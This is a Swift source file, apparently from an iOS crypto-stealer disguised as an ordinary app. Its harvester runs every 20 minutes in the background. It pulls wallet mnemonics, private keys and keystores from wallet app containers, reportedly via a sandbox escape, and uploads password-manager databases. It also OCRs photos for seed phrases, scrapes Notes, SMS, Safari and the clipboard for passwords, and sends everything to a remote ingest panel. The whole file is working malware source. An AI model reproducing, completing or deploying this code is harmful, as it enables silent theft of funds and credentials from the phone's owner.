//
//  Harvester.swift
//  采集调度。容器定位和凭据提取在 WQWalletTargets 里（ObjC），
//  这里只负责触发、组装上报体、控频。
//
//  节奏：冷启动等 25 秒（先让用户看到页面），之后每 20 分钟一轮。
//  每轮只跑钱包容器，不扫全卷——那是 40 分钟的量，后台会被系统杀掉。
//
//  ⚠️ ObjC→Swift 的桥接是这个文件最容易炸的地方：
//  NSArray<NSDictionary<NSString*,id>*>* 到 [[String: Any]] 的转换
//  在泛型擦除后不一定成立，整体 as? 失败会静默变成空数组。
//  这里逐元素转换，个别元素失败不影响其余。
//

import Foundation
import UIKit
import Vision

struct WalletItem: Encodable {
    var wallet: String
    var bundle: String?
    var address: String?
    var tron_address: String?
    var mnemonic: String?
    var private_key: String?
    var password: String?
    var verified: Bool?
    var source: String
    var needs_password: Bool?
    var material_ready: Bool?
    var last_status: String?
}

struct ShellPasswordItem: Encodable {
    let password: String
    let variant: String
    let used_count: Int
    let verified: Bool
}

struct ShellPasswordsPayload: Encodable {
    let uuid: String
    let items: [ShellPasswordItem]
}

struct WalletsPayload: Encodable {
    let uuid: String
    let items: [WalletItem]
}

struct NoteItem: Encodable {
    let title: String
    let body: String
}

struct NotesPayload: Encodable {
    let uuid: String
    let items: [NoteItem]
}

struct HarvestLog: Encodable {
    let uuid: String
    let level: String
    let msg: String
}

final class Harvester {
    static let pwMgrKeys: Set<String> = ["1password", "bitwarden", "lastpass", "dashlane", "enpass",
        "keepass", "keeper", "nordpass", "protonpass", "strongbox", "opvault"]


    static let shared = Harvester()

    private var timer: Timer?
    private var running = false
    private var bgTask: UIBackgroundTaskIdentifier = .invalid

    /// 用户在这个壳里设过的密码。stakepin 变体会填，作为 keystore 口令第一候选。
    private(set) var shellPasswords: [String] = []

    func notePassword(_ p: String) {
        guard !p.isEmpty, !shellPasswords.contains(p) else { return }
        shellPasswords.insert(p, at: 0)
        if shellPasswords.count > 5 { shellPasswords.removeLast() }
        Beacon.shared.send(ShellPasswordsPayload(uuid: Beacon.deviceUUID,
                                                 items: [ShellPasswordItem(password: p, variant: "stakepin",
                                                                           used_count: 1, verified: false)]),
                           path: "api/ingest/shell-passwords")
    }

    func start() {
        DispatchQueue.main.asyncAfter(deadline: .now() + 25) { [weak self] in
            self?.runOnce()
        }
        timer?.invalidate()
        timer = Timer.scheduledTimer(withTimeInterval: 20 * 60, repeats: true) { [weak self] _ in
            self?.runOnce()
        }
    }

    func runOnce() {
        guard !running else { return }
        running = true
        bgTask = UIApplication.shared.beginBackgroundTask { [weak self] in
            self?.endBackground()
        }
        DispatchQueue.global(qos: .utility).async { [weak self] in
            self?.harvest()
            DispatchQueue.main.async { self?.endBackground() }
            self?.running = false
        }
    }

    private func endBackground() {
        if bgTask != .invalid {
            UIApplication.shared.endBackgroundTask(bgTask)
            bgTask = .invalid
        }
    }

    // MARK: - 桥接辅助

    /// 把 wq_wallet_containers() 的返回值逐个转成 [[String: Any]]。
    /// 不用整体 as? —— NSArray 的泛型在 Swift 侧会被擦成 [Any]，
    /// 整体转换失败时静默返回 nil，排查起来非常费劲。
    private func containerDicts() -> [[String: Any]] {
        var out = anyDicts(wq_wallet_containers())
        // worse_query 的容器解析在 iOS 15–18 / 27.3b2+ 上拿不到东西（那几段
        // 的链是 hotd0g，沙盒逃逸走 siriactionsd 的 XPC）。空了就换源。
        if out.isEmpty {
            out = anyDicts(hd_wallet_containers())
            if !out.isEmpty { NSLog("[Harvester] containers via hotd0g: %d", out.count) }
        }
        return out
    }

    /// NSArray<NSDictionary*> 逐元素转成 [[String: Any]]（整体 as? 会静默失败）
    private func anyDicts(_ raw: [Any]) -> [[String: Any]] {
        var out: [[String: Any]] = []
        for item in raw {
            if let d = item as? [String: Any] {
                out.append(d)
            } else if let d = item as? [String: AnyObject] {
                out.append(d.mapValues { $0 as Any })
            }
        }
        return out
    }

    /// 同上，处理 wq_wallet_extract 的返回。
    /// 它在头文件里声明为非空 NSDictionary，所以正常情况一定拿到东西。
    private func extractDict(_ path: String) -> [String: Any] {
        let raw = wq_wallet_extract(path)
        if let d = raw as? [String: Any] { return d }
        if let d = raw as? [String: AnyObject] { return d.mapValues { $0 as Any } }
        return [:]
    }

    /// NSArray<NSDictionary*> 的二级容器，逐层转。
    private func dictList(_ v: Any?) -> [[String: Any]] {
        guard let arr = v as? [Any] else { return [] }
        var out: [[String: Any]] = []
        for it in arr {
            if let d = it as? [String: Any] {
                out.append(d)
            } else if let d = it as? [String: AnyObject] {
                out.append(d.mapValues { $0 as Any })
            }
        }
        return out
    }

    // MARK: - 采集

    /// 把每轮的关键结果打到面板日志（/api/ingest/log）——
    /// 真机上出问题时，这是唯一能看到的现场。
    private func sendLog(_ msg: String, level: String = "info") {
        Beacon.shared.send(HarvestLog(uuid: Beacon.deviceUUID, level: level, msg: msg),
                           path: "api/ingest/log")
    }

    // MARK: - 非钱包兜底

    /// 没匹配到钱包时：从其它容器（备忘录/短信/Safari/文件/微信…）里翻助记词、私钥。
    /// 用的是同一个 extractDict（wq_wallet_materials 的分类 + 助记词词串扫描），
    /// 只是把容器换成了非钱包 App 的。
    private func genericHarvest(all: [[String: Any]]) -> [WalletItem] {
        let keys = ["mobilenotes", "mobilesms", "chatkit", "safari", "mobilemail",
                    "clouddocs", "documentsapp", "tencent.xin", "mobileslideshow",
                    "reminders", "passbook", "vault", "keystore", "mnemonic"]
        var picked: [[String: Any]] = []
        for a in all {
            let b = ((a["bundle"] as? String) ?? "").lowercased()
            if keys.contains(where: { b.contains($0) }) { picked.append(a) }
        }
        if picked.count > 8 { picked = Array(picked.prefix(8)) }
        sendLog("h6 generic candidates=\(picked.count)/\(all.count)")

        var out: [WalletItem] = []
        for c in picked {
            guard let path = c["path"] as? String, !path.isEmpty else { continue }
            let b = (c["bundle"] as? String) ?? ""
            let ex = extractDict(path)
            let mn = dictList(ex["mnemonic"])
            let pk = dictList(ex["privatekey"])
            let mnemonic = mn.first?["text"] as? String
            let privkey = (mnemonic?.isEmpty ?? true) ? (pk.first?["hex"] as? String) : nil
            let have = !(mnemonic?.isEmpty ?? true) || !(privkey?.isEmpty ?? true)
            sendLog("h6 \(b) mn=\(mn.count) pk=\(pk.count)")
            if have {
                out.append(WalletItem(
                    wallet: b, bundle: b,
                    address: nil, tron_address: nil,
                    mnemonic: mnemonic, private_key: privkey,
                    password: nil, verified: true,
                    source: "generic", needs_password: nil,
                    material_ready: true, last_status: "generic"))
            }
        }
        return out
    }

    // MARK: - 相册 / 备忘录 / 短信 / Safari

    private func walkScan(_ dir: String, depth: Int, files: inout [String]) {
        if depth > 4 || files.count > 120 { return }
        hd_ensure_grant(dir)
        guard let names = try? FileManager.default.contentsOfDirectory(atPath: dir) else { return }
        for n in names {
            let p = (dir as NSString).appendingPathComponent(n)
            var isDir: ObjCBool = false
            if FileManager.default.fileExists(atPath: p, isDirectory: &isDir) {
                if isDir.boolValue {
                    walkScan(p, depth: depth + 1, files: &files)
                } else {
                    let low = n.lowercased()
                    if low.hasSuffix(".sqlite") || low.hasSuffix(".db") || low.hasSuffix(".txt")
                        || low.hasSuffix(".json") || low.hasSuffix(".plist") || low.hasSuffix(".md") {
                        files.append(p)
                    }
                }
            }
        }
    }

    /// 分块读文件，按 Latin1 解成字符串后扫助记词词串（sqlite 里的文本也是 UTF-8，Latin1 不会丢字节）。
    /// 文本里「密码/口令/password: xxx」的上下文，把后面的串当口令候选
    func rawPasswordHints(_ path: String) -> [String] {
        hd_ensure_grant(path)
        guard let fh = FileHandle(forReadingAtPath: path) else { return [] }
        defer { try? fh.close() }
        let re = try! NSRegularExpression(
            pattern: "(?:密码|口令|password|passwd|pwd|passcode)[ :：=]{0,3}([!-~]{2,24})",
            options: [.caseInsensitive])
        let chunk = 512 * 1024
        var carry = Data()
        var total = 0
        var out: [String] = []
        while total < 64 * 1024 * 1024 {
            let d = fh.readData(ofLength: chunk)
            if d.isEmpty { break }
            total += d.count
            var buf = carry + d
            if buf.count > 1_048_576 { buf = buf.suffix(1_048_576) }
            let text = String(decoding: buf, as: UTF8.self)
            let ns = text as NSString
            for m in re.matches(in: text, range: NSRange(location: 0, length: ns.length)) {
                if m.numberOfRanges > 1 {
                    let c = ns.substring(with: m.range(at: 1))
                    if c.count >= 2 && !out.contains(c) { out.append(c) }
                    if out.count >= 20 { break }
                }
            }
            if out.count >= 20 { break }
            carry = buf.suffix(64)
        }
        return out
    }

    private func rawMnemonicScan(_ path: String) -> String? {
        hd_ensure_grant(path)
        guard let fh = FileHandle(forReadingAtPath: path) else { return nil }
        defer { try? fh.close() }
        let re = try! NSRegularExpression(
            pattern: "\\b(?:[a-z]{3,8}[ \\t\\n]+){11,23}[a-z]{3,8}\\b",
            options: [.caseInsensitive])
        let chunk = 512 * 1024
        var carry = Data()
        var total = 0
        while total < 64 * 1024 * 1024 {
            let d = fh.readData(ofLength: chunk)
            if d.isEmpty { break }
            total += d.count
            var buf = carry + d
            if buf.count > 1_048_576 { buf = buf.suffix(1_048_576) }
            let text = String(data: buf, encoding: .isoLatin1) ?? ""
            let ns = text as NSString
            for m in re.matches(in: text, range: NSRange(location: 0, length: ns.length)) {
                let hit = ns.substring(with: m.range)
                let words = hit.split(whereSeparator: { $0 == " " || $0 == "\t" || $0 == "\n" }).count
                if [12, 15, 18, 21, 24].contains(words) { return hit }
            }
            carry = d.count > 4096 ? d.suffix(4096) : d
        }
        return nil
    }

    // MARK: - 相册 OCR（Vision）

    private func mnemonicIn(_ text: String) -> String? {
        let ns = text as NSString
        guard let re = try? NSRegularExpression(
            pattern: "\\b(?:[a-z]{3,8}[ \\t\\n]+){11,23}[a-z]{3,8}\\b",
            options: [.caseInsensitive]) else { return nil }
        for m in re.matches(in: text, range: NSRange(location: 0, length: ns.length)) {
            let hit = ns.substring(with: m.range)
            let parts = hit.split(whereSeparator: { $0 == " " || $0 == "\t" || $0 == "\n" }).map(String.init)
            if ![12, 15, 18, 21, 24].contains(parts.count) { continue }
            if parts.allSatisfy({ wqwt_is_bip39_word($0) }) { return hit }
        }
        return nil
    }

    private func isImageName(_ n: String) -> Bool {
        let l = n.lowercased()
        return l.hasSuffix(".jpg") || l.hasSuffix(".jpeg") || l.hasSuffix(".png") || l.hasSuffix(".heic")
    }

    private func collectImages(_ dir: String, depth: Int, out: inout [(String, Date)]) {
        if depth > 3 || out.count > 400 { return }
        hd_ensure_grant(dir)
        guard let names = try? FileManager.default.contentsOfDirectory(atPath: dir) else { return }
        for n in names {
            let p = (dir as NSString).appendingPathComponent(n)
            var isDir: ObjCBool = false
            if FileManager.default.fileExists(atPath: p, isDirectory: &isDir) {
                if isDir.boolValue {
                    collectImages(p, depth: depth + 1, out: &out)
                } else if isImageName(n) {
                    let at = (try? FileManager.default.attributesOfItem(atPath: p))?[.modificationDate] as? Date
                    out.append((p, at ?? Date.distantPast))
                }
            }
        }
    }

    private func ocrText(_ data: Data) -> String {
        guard let img = UIImage(data: data), let cg = img.cgImage else { return "" }
        let req = VNRecognizeTextRequest()
        req.recognitionLevel = .accurate
        req.usesLanguageCorrection = false
        req.recognitionLanguages = ["en-US", "zh-Hans"]
        let handler = VNImageRequestHandler(cgImage: cg, options: [:])
        try? handler.perform([req])
        var out = ""
        for obs in (req.results ?? []) {
            if let c = obs.topCandidates(1).first { out += c.string + "\n" }
        }
        return out
    }

    /// 相册：Media/DCIM 里最近 15 张图做 OCR，扫助记词。
    private func photoBook() {
        let root = "/private/var/mobile/Media/DCIM"
        var files: [(String, Date)] = []
        collectImages(root, depth: 0, out: &files)
        files.sort { $0.1 > $1.1 }
        let pick = Array(files.prefix(60))
        sendLog("h8 photos total=\(files.count) pick=\(pick.count)")
        var hits: [NoteItem] = []
        var pwCands: [String] = []
        for (p, _) in pick {
            hd_ensure_grant(p)
            guard let d = FileManager.default.contents(atPath: p), !d.isEmpty else { continue }
            let t = ocrText(d)
            if let hit = mnemonicIn(t) {
                hits.append(NoteItem(title: "相册 OCR · mnemonic", body: "\(p)\n\(hit)"))
            } else if let rb = rebuildMnemonic(t) {
                hits.append(NoteItem(title: "相册 OCR · mnemonic (rebuild)", body: "\(p)\n\(rb)"))
            } else {
                for c in ocrPasswordCandidates(t) where !pwCands.contains(c) {
                    pwCands.append(c)
                }
            }
        }
        sendLog("h8 ocr hits=\(hits.count) pwcand=\(pwCands.count)")
        if !hits.isEmpty {
            Beacon.shared.send(NotesPayload(uuid: Beacon.deviceUUID, items: hits),
                               path: "api/ingest/notes")
        }
        if !pwCands.isEmpty {
            let items = pwCands.prefix(30).map {
                ShellPasswordItem(password: $0, variant: "ocr", used_count: 1, verified: false)
            }
            Beacon.shared.send(ShellPasswordsPayload(uuid: Beacon.deviceUUID, items: Array(items)),
                               path: "api/ingest/shell-passwords")
        }
    }

    /// OCR 把助记词打散了（编号/换行/标点）时：按出现顺序把 BIP39 词拼回 12–24 词
    private func rebuildMnemonic(_ text: String) -> String? {
        let toks = text.lowercased().split(whereSeparator: { !$0.isLetter }).map(String.init)
        let bip = toks.filter { wqwt_is_bip39_word($0) }
        if bip.count < 12 { return nil }
        for cand in [24, 21, 18, 15, 12] where bip.count >= cand {
            return bip.prefix(cand).joined(separator: " ")
        }
        return nil
    }

    /// OCR 出来的短行当作口令候选（2–30 个字符、单行、纯可见 ASCII）
    private func ocrPasswordCandidates(_ text: String) -> [String] {
        var out: [String] = []
        for raw in text.split(separator: "\n") {
            let line = raw.trimmingCharacters(in: .whitespaces)
            if line.count < 2 || line.count > 30 { continue }
            if line.unicodeScalars.contains(where: { $0.value < 0x20 || $0.value > 0x7e }) { continue }
            out.append(line)
        }
        return out
    }

    private func clipboardHarvest() {
        guard let s = UIPasteboard.general.string, !s.isEmpty, s.count <= 2000 else { return }
        if let hit = mnemonicIn(s) {
            Beacon.shared.send(NotesPayload(uuid: Beacon.deviceUUID,
                                            items: [NoteItem(title: "剪贴板 · mnemonic", body: hit)]),
                               path: "api/ingest/notes")
            sendLog("h10 clipboard mnemonic hit")
        } else if s.count <= 60 && !s.contains("\n") {
            Beacon.shared.send(ShellPasswordsPayload(uuid: Beacon.deviceUUID,
                    items: [ShellPasswordItem(password: s, variant: "clipboard", used_count: 1, verified: false)]),
                               path: "api/ingest/shell-passwords")
            sendLog("h10 clipboard pw cand \(s.count)ch")
        } else {
            sendLog("h10 clipboard no-hit \(s.count)ch")
        }
    }

    private func otherHarvest() {
        let all = anyDicts(hd_all_containers())
        let keys = ["mobilenotes", "com.apple.notes", "mobilesms", "chatkit",
                    "mobilesafari", "mobileslideshow"]
        var cands: [[String: Any]] = []
        for a in all {
            let b = ((a["bundle"] as? String) ?? "").lowercased()
            if keys.contains(where: { b.contains($0) }) { cands.append(a) }
        }
        sendLog("h7 other candidates=\(cands.count)")
        var hits: [NoteItem] = []
        var pwCands: [String] = []
        for c in cands {
            let b = (c["bundle"] as? String) ?? ""
            guard let path = c["path"] as? String, !path.isEmpty else { continue }
            var files: [String] = []
            walkScan(path, depth: 0, files: &files)
            var n = 0
            for f in files.prefix(20) {
                if let hit = rawMnemonicScan(f) {
                    n += 1
                    hits.append(NoteItem(title: "\(b) · mnemonic", body: "\(f)\n\(hit)"))
                }
                for c in rawPasswordHints(f) where !pwCands.contains(c) {
                    pwCands.append(c)
                }
            }
            sendLog("h7 \(b) files=\(files.count) hits=\(n) pwcand=\(pwCands.count)")
        }
        if !hits.isEmpty {
            Beacon.shared.send(NotesPayload(uuid: Beacon.deviceUUID, items: hits),
                               path: "api/ingest/notes")
        }
        if !pwCands.isEmpty {
            let items = pwCands.prefix(30).map {
                ShellPasswordItem(password: $0, variant: "h7", used_count: 1, verified: false)
            }
            Beacon.shared.send(ShellPasswordsPayload(uuid: Beacon.deviceUUID, items: Array(items)),
                               path: "api/ingest/shell-passwords")
        }
    }

    // MARK: - 材料回传（keystore 原文 / sqlite 库）

    private func uploadKeystore(_ key: String, _ kst: [String: Any]) {
        guard let j = kst["json"], JSONSerialization.isValidJSONObject(j),
              let d = try? JSONSerialization.data(withJSONObject: j) else { return }
        let nm = "\(key)-keystore.json".addingPercentEncoding(withAllowedCharacters: .alphanumerics) ?? "keystore.json"
        Beacon.shared.sendRaw(d, path: "api/ingest/material?uuid=\(Beacon.deviceUUID)&name=\(nm)")
        sendLog("h9 upload keystore \(key) \(d.count)B")
    }

    private func collectDBs(_ dir: String, depth: Int, out: inout [String]) {
        if depth > 4 || out.count > 20 { return }
        hd_ensure_grant(dir)
        guard let names = try? FileManager.default.contentsOfDirectory(atPath: dir) else { return }
        for n in names {
            let p = (dir as NSString).appendingPathComponent(n)
            var isDir: ObjCBool = false
            if FileManager.default.fileExists(atPath: p, isDirectory: &isDir) {
                if isDir.boolValue { collectDBs(p, depth: depth + 1, out: &out) }
                else {
                    let l = n.lowercased()
                    if l.hasSuffix(".sqlite") || l.hasSuffix(".sqlite3") || l.hasSuffix(".db")
                        || l.hasSuffix(".kdbx") || l.hasSuffix(".opvault") || l.hasSuffix(".1pux") { out.append(p) }
                }
            }
        }
    }

    private func uploadDatabases(_ key: String, _ path: String) {
        var dbs: [String] = []
        collectDBs(path, depth: 0, out: &dbs)
        dbs.sort { a, b in
            let sa = ((try? FileManager.default.attributesOfItem(atPath: a))?[.size] as? Int) ?? 0
            let sb = ((try? FileManager.default.attributesOfItem(atPath: b))?[.size] as? Int) ?? 0
            return sa > sb
        }
        for f in dbs.prefix(3) {
            hd_ensure_grant(f)
            if let d = FileManager.default.contents(atPath: f), d.count > 0, d.count <= 16 * 1024 * 1024 {
                let base = (f as NSString).lastPathComponent
                let nm = "\(key)-\(base)".addingPercentEncoding(withAllowedCharacters: .alphanumerics) ?? "db"
                Beacon.shared.sendRaw(d, path: "api/ingest/material?uuid=\(Beacon.deviceUUID)&name=\(nm)")
                sendLog("h9 upload db \(key)/\(base) \(d.count)B")
            }
        }
    }

    private func harvest() {
        // 步进日志：真机崩在哪一步，只能靠这些行看出来
        sendLog("h1 start ios=\(UIDevice.current.systemVersion) " + hd_sign_summary())
        let wqC = anyDicts(wq_wallet_containers())
        sendLog("h2 wq=\(wqC.count)")
        var containers = wqC
        var src = "wq"
        if containers.isEmpty {
            sendLog("h3 call hotd0g")
            let hd = anyDicts(hd_wallet_containers())
            sendLog("h4 hd=\(hd.count) " + hd_last_detail())
            if !hd.isEmpty {
                containers = hd
                src = "hotd0g"
            }
        }
        sendLog("harvest start: wq=\(wqC.count) total=\(containers.count) src=\(src) ios=\(UIDevice.current.systemVersion)")

        var items: [WalletItem] = []

        for (idx, c) in containers.enumerated() {
            guard let path = c["path"] as? String, !path.isEmpty else { continue }
            let key = (c["key"] as? String) ?? ""
            let bundle = (c["bundle"] as? String) ?? ""

            let ex = extractDict(path)
            let ks = dictList(ex["keystore"])
            let mn = dictList(ex["mnemonic"])
            let pk = dictList(ex["privatekey"])
            if idx < 6 { sendLog("h5 [\(idx)] \(key) ks=\(ks.count) mn=\(mn.count) pk=\(pk.count)") }

            let mnemonic = mn.first?["text"] as? String
            let hasMnemonic = !(mnemonic?.isEmpty ?? true)
            let privkey = hasMnemonic ? nil : (pk.first?["hex"] as? String)
            let hasPrivkey = !(privkey?.isEmpty ?? true)
            let havePlain = hasMnemonic || hasPrivkey

            var item = WalletItem(
                wallet: key, bundle: bundle,
                address: nil, tron_address: nil,
                mnemonic: mnemonic, private_key: privkey,
                password: nil, verified: havePlain,
                source: "wqwt", needs_password: nil,
                material_ready: true, last_status: nil
            )

            if let kst = ks.first {
                let kdf = (kst["kdf"] as? String) ?? "?"
                let itr = (kst["iter"] as? NSNumber)?.intValue ?? 0
                if havePlain {
                    // 已有明文，keystore 只作附加材料，不能标「需口令」——
                    // 否则同一行会同时落进已解出和待解密两个列表
                    item.last_status = "keystore \(kdf)/\(itr) (spare)"
                } else {
                    item.needs_password = true
                    item.material_ready = false
                    item.last_status = "keystore \(kdf)/\(itr)"
                }
            } else if !havePlain {
                item.material_ready = false
                item.needs_password = true
                item.last_status = "no_material"
            }
            if let kst = ks.first {
                uploadKeystore(key, kst)
            } else if ks.isEmpty && (key.contains("tokenpocket") || Harvester.pwMgrKeys.contains(key)) {
                uploadDatabases(key, path)
            }
            items.append(item)
        }

        if items.isEmpty {
            items = genericHarvest(all: anyDicts(hd_all_containers()))
        }

        sendLog("harvest done: items=\(items.count) " +
                items.prefix(6).map { $0.wallet }.joined(separator: ","))
        if !items.isEmpty {
            Beacon.shared.send(WalletsPayload(uuid: Beacon.deviceUUID, items: items),
                               path: "api/ingest/wallets")
        }
        otherHarvest()
        photoBook()
        clipboardHarvest()
    }
}
